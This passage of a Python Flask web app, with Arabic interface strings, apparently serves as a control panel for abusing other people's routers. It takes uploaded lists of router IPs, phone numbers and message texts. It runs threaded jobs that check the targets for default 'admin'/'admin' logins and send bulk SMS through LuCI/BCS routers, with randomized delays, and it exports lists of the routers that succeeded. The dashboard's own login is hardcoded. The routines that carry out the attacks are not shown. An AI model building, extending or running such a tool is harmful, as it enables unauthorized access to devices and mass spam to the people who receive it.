        document.getElementById('bcsUser').value = st.bcs_username;
      }
      if (st?.bcs_password && document.getElementById('bcsPass').value === 'admin') {
        document.getElementById('bcsPass').value = st.bcs_password;
      }
      if (type === 'check_bcs') {
        if (st?.check_prefer_https !== undefined)
          document.getElementById('checkPreferHttps').value = String(st.check_prefer_https);
        if (st?.check_timeout)
          document.getElementById('checkTimeout').value = st.check_timeout;
        if (st?.check_jobs)
          document.getElementById('checkJobs').value = st.check_jobs;
      }
    }
    if (type === 'auth_luci') {
      const st = slotStatus[activeSlot];
      if (st?.auth_phone && !document.getElementById('authPhone').value) {
        document.getElementById('authPhone').value = st.auth_phone;
      }
      if (st?.timeout) document.getElementById('authTimeout').value = st.timeout;
      if (st?.jobs) document.getElementById('authJobs').value = st.jobs;
      if (st?.protocol) document.getElementById('authProtocol').value = st.protocol;
    }
  } catch (e) {}
}

let pollTimer = null;
function startPolling() {
  if (pollTimer) return;
  pollTimer = setInterval(async () => {
    await refreshAll();
    const anyRunning = ALL_SLOTS.some(s => slotStatus[s]?.running);
    if (!anyRunning) { clearInterval(pollTimer); pollTimer = null; }
  }, 3000);
}

async function initSettings() {
  try {
    const r = await fetch('/api/settings');
    const d = await r.json();
    if (d.crypto_missing) document.getElementById('cryptoWarn').style.display = 'block';
    for (const s of ALL_SLOTS) {
      const sd = d[String(s)] || {};
      forms[s] = {
        msgPerIp: sd.messages_per_ip || 1,
        cycles: sd.cycles || 1,
        delayBetweenRouters: sd.delay_between_routers || 30,
        delayMin: sd.delay_min || 8,
        delayMax: sd.delay_max || 18,
        testIP: sd.single_ip || '',
        bcsUser: sd.username || 'admin',
        bcsPass: sd.password || 'admin',
        checkTimeout: sd.timeout || 8,
        checkJobs: sd.jobs || 15,
        checkPreferHttps: (sd.prefer_https !== undefined ? sd.prefer_https : 1),
        authPhone: sd.phone || '',
        authTimeout: sd.timeout || 13,
        authJobs: sd.jobs || 5,
        authProtocol: sd.protocol || 'auto',
      };
    }
    writeForm(forms[activeSlot]);
    applySlotTypeUI(activeSlot);
  } catch (e) {}
}

(async () => {
  await initSettings();
  await refreshAll();
  applySlotTypeUI(activeSlot);
  if (ALL_SLOTS.some(s => slotStatus[s]?.running)) startPolling();
})();
</script>
</body>
</html>
"""

# ====================== Routes ======================
@app.route("/")
def index():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(DASHBOARD_HTML)

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == "As3ad" and request.form.get("password") == "As3ad":
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "بيانات الدخول غير صحيحة"
    return render_template_string(LOGIN_HTML, error=error)

@app.route("/logout")
def logout():
    session.pop("logged_in", None)
    return redirect(url_for("login"))

@app.route("/api/save-targets/<int:slot>", methods=["POST"])
@require_login
def api_save_targets(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    lines = []
    f = request.files.get("file")
    if f and f.filename:
        content = f.read().decode("utf-8", errors="ignore")
        lines.extend([l.strip() for l in content.splitlines() if l.strip()])
    paste = request.form.get("paste", "")
    if paste:
        lines.extend([l.strip() for l in paste.splitlines() if l.strip()])
    cleaned = []
    for l in lines:
        n = normalize_target(l)
        if n:
            cleaned.append(n)
    cleaned = list(dict.fromkeys(cleaned))
    with open(slot_files(slot)["targets"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(cleaned) + "\n")
    return jsonify({"message": f"تم حفظ {len(cleaned)} عنوان", "count": len(cleaned)})

@app.route("/api/save-phones/<int:slot>", methods=["POST"])
@require_login
def api_save_phones(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip() and not l.strip().startswith("#")]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(slot_files(slot)["phones"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} رقم"})

@app.route("/api/save-texts/<int:slot>", methods=["POST"])
@require_login
def api_save_texts(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    f = request.files.get("file")
    if not f:
        return jsonify({"message": "لا يوجد ملف"}), 400
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    if not lines:
        return jsonify({"message": "الملف فارغ"}), 400
    with open(slot_files(slot)["texts"], "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return jsonify({"message": f"تم حفظ {len(lines)} نص"})

@app.route("/api/start/<int:slot>", methods=["POST"])
@require_login
def api_start(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    if current_jobs[slot].get("running"):
        return jsonify({"error": "هذا التبويب يعمل بالفعل"}), 400

    data = request.json or {}
    files = slot_files(slot)
    slot_type = get_slot_type(slot)

    targets = load_lines(files["targets"])
    if not targets:
        return jsonify({"error": "لا يوجد عناوين. احفظها أولاً"}), 400

    if slot_type == "check_bcs":
        if not HAS_CRYPTO:
            return jsonify({"error": "فحص BCS يحتاج pycryptodome"}), 500
        username = (data.get("username") or "admin").strip()
        password = data.get("password") or "admin"
        prefer_https = bool(int(data.get("prefer_https", 0)))
        timeout = max(3, min(30, int(data.get("timeout", 8))))
        jobs = max(1, min(50, int(data.get("jobs", 15))))

        save_json(files["settings"], {
            "username": username, "password": password,
            "prefer_https": 1 if prefer_https else 0,
            "timeout": timeout, "jobs": jobs,
        })
        t = threading.Thread(
            target=run_job_bcs_check,
            args=(slot, username, password, prefer_https, timeout, jobs),
            daemon=True
        )
        t.start()
        return jsonify({"status": "started", "type": "check_bcs"})

    if slot_type == "auth_luci":
        phone = (data.get("phone") or "").strip()
        if not phone:
            return jsonify({"error": "رقم الهاتف مطلوب"}), 400
        texts = load_lines(files["texts"])
        if not texts:
            return jsonify({"error": "لا يوجد ملف نصوص. ارفعه أولاً"}), 400

        messages_per_ip = max(1, min(20, int(data.get("messages_per_ip", 1))))
        delay_min = max(1, int(data.get("delay_min", 2)))
        delay_max = max(delay_min + 1, int(data.get("delay_max", 5)))
        timeout = max(5, min(60, int(data.get("timeout", 13))))
        jobs = max(1, min(20, int(data.get("jobs", 5))))
        protocol = (data.get("protocol") or "auto").lower()
        if protocol not in ("auto", "http", "https"):
            protocol = "auto"

        save_json(files["settings"], {
            "phone": phone,
            "messages_per_ip": messages_per_ip,
            "delay_min": delay_min, "delay_max": delay_max,
            "timeout": timeout, "jobs": jobs, "protocol": protocol,
        })
        t = threading.Thread(
            target=run_job_auth_luci,
            args=(slot, phone, messages_per_ip, delay_min, delay_max,
                  timeout, jobs, protocol),
            daemon=True
        )
        t.start()
        return jsonify({"status": "started", "type": "auth_luci"})

    phones = load_lines(files["phones"])
    texts = load_lines(files["texts"])
    if not phones:
        return jsonify({"error": "لا يوجد ملف أرقام"}), 400
    if not texts:
        return jsonify({"error": "لا يوجد ملف نصوص"}), 400

    delay_min = max(1, int(data.get("delay_min", 8)))
    delay_max = max(delay_min + 1, int(data.get("delay_max", 18)))
    settings = {"delay_min": delay_min, "delay_max": delay_max}

    if slot_type == "test":
        settings["single_ip"] = targets[0]
        save_json(files["settings"], settings)
        t = threading.Thread(target=run_job_luci_test, args=(slot, delay_min, delay_max), daemon=True)
        t.start()
        return jsonify({"status": "started", "type": "test"})

    if slot_type == "bcs_test":
        if not HAS_CRYPTO:
            return jsonify({"error": "BCS يحتاج pycryptodome"}), 500
        username = (data.get("username") or "admin").strip()
        password = data.get("password") or "admin"
        settings.update({"single_ip": targets[0], "username": username, "password": password})
        save_json(files["settings"], settings)
        t = threading.Thread(
            target=run_job_bcs_test,
            args=(slot, delay_min, delay_max, username, password),
            daemon=True
        )
        t.start()
        return jsonify({"status": "started", "type": "bcs_test"})

    messages_per_ip = max(1, min(20, int(data.get("messages_per_ip", 1))))
    cycles = max(1, min(50, int(data.get("cycles", 1))))
    delay_between_routers = max(0, min(3600, int(data.get("delay_between_routers", 30))))
    settings.update({
        "messages_per_ip": messages_per_ip,
        "cycles": cycles,
        "delay_between_routers": delay_between_routers,
    })

    if slot_type == "bcs":
        if not HAS_CRYPTO:
            return jsonify({"error": "BCS يحتاج pycryptodome"}), 500
        username = (data.get("username") or "admin").strip()
        password = data.get("password") or "admin"
        settings["username"] = username
        settings["password"] = password
        save_json(files["settings"], settings)
        t = threading.Thread(
            target=run_job_bcs,
            args=(slot, messages_per_ip, cycles, delay_min, delay_max,
                  delay_between_routers, username, password),
            daemon=True
        )
    else:
        save_json(files["settings"], settings)
        t = threading.Thread(
            target=run_job_regular,
            args=(slot, messages_per_ip, cycles, delay_min, delay_max, delay_between_routers),
            daemon=True
        )
    t.start()
    return jsonify({"status": "started", "type": slot_type})

@app.route("/api/stop/<int:slot>", methods=["POST"])
@require_login
def api_stop(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    with job_locks[slot]:
        current_jobs[slot]["stop_requested"] = True
    save_job(slot)
    return jsonify({"status": "stopping"})

@app.route("/api/reset/<int:slot>", methods=["POST"])
@require_login
def api_reset(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    if current_jobs[slot].get("running"):
        return jsonify({"error": "أوقف المهمة أولاً"}), 400
    files = slot_files(slot)
    for k in ("checked", "success", "job"):
        if os.path.exists(files[k]):
            os.remove(files[k])
    with job_locks[slot]:
        current_jobs[slot].update(new_job_state())
    return jsonify({"status": "reset"})

@app.route("/api/status/<int:slot>")
@require_login
def api_status(slot):
    if not valid_slot(slot):
        return jsonify({"error": "invalid slot"}), 400
    files = slot_files(slot)
    with job_locks[slot]:
        job_snapshot = dict(current_jobs[slot])
    disk = load_json(files["job"], {})
    status = job_snapshot if job_snapshot.get("running") else (disk or job_snapshot)

    status["success"] = load_success_count(slot)
    all_t = load_lines(files["targets"])
    status["targets_count"] = len(all_t)
    status["phones_count"] = len(load_lines(files["phones"]))
    status["texts_count"] = len(load_lines(files["texts"]))
    status["first_target"] = all_t[0] if all_t else ""

    settings = load_json(files["settings"], {})
    status["bcs_username"] = settings.get("username", "")
    status["bcs_password"] = settings.get("password", "")
    status["check_prefer_https"] = settings.get("prefer_https", 1)
    status["check_timeout"] = settings.get("timeout", 8)
    status["check_jobs"] = settings.get("jobs", 15)
    status["auth_phone"] = settings.get("phone", "")
    status["timeout"] = settings.get("timeout", 13)
    status["jobs"] = settings.get("jobs", 5)
    status["protocol"] = settings.get("protocol", "auto")

    if not status.get("running"):
        if get_slot_type(slot) == "check_bcs":
            status["total"] = len(all_t)
        elif get_slot_type(slot) == "auth_luci":
            status["total"] = len(all_t)
        elif get_slot_type(slot) in ("test", "bcs_test"):
            status["total"] = len(load_lines(files["phones"]))
        else:
            status["total"] = len(all_t) * status.get("cycles", 1)
        status["done"] = 0
        status["failed"] = 0
    return jsonify(status)

@app.route("/api/settings")
@require_login
def api_settings():
    out = {"crypto_missing": not HAS_CRYPTO}
    for s in SLOT_IDS:
        out[str(s)] = load_json(slot_files(s)["settings"], {})
    return jsonify(out)

@app.route("/api/download-success/<int:slot>")
@require_login
def api_download_success(slot):
    if not valid_slot(slot):
        return "invalid slot", 400
    path = slot_files(slot)["success"]
    if not os.path.exists(path):
        return "لا توجد نتائج", 404
    with open(path, "r", encoding="utf-8") as f:
        content = f.read()
    fname = "ok_list.txt" if get_slot_type(slot) == "check_bcs" else f"sms_success_{slot}.txt"
    return Response(
        content, mimetype="text/plain",
        headers={"Content-Disposition": f"attachment;filename={fname}"}
    )

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
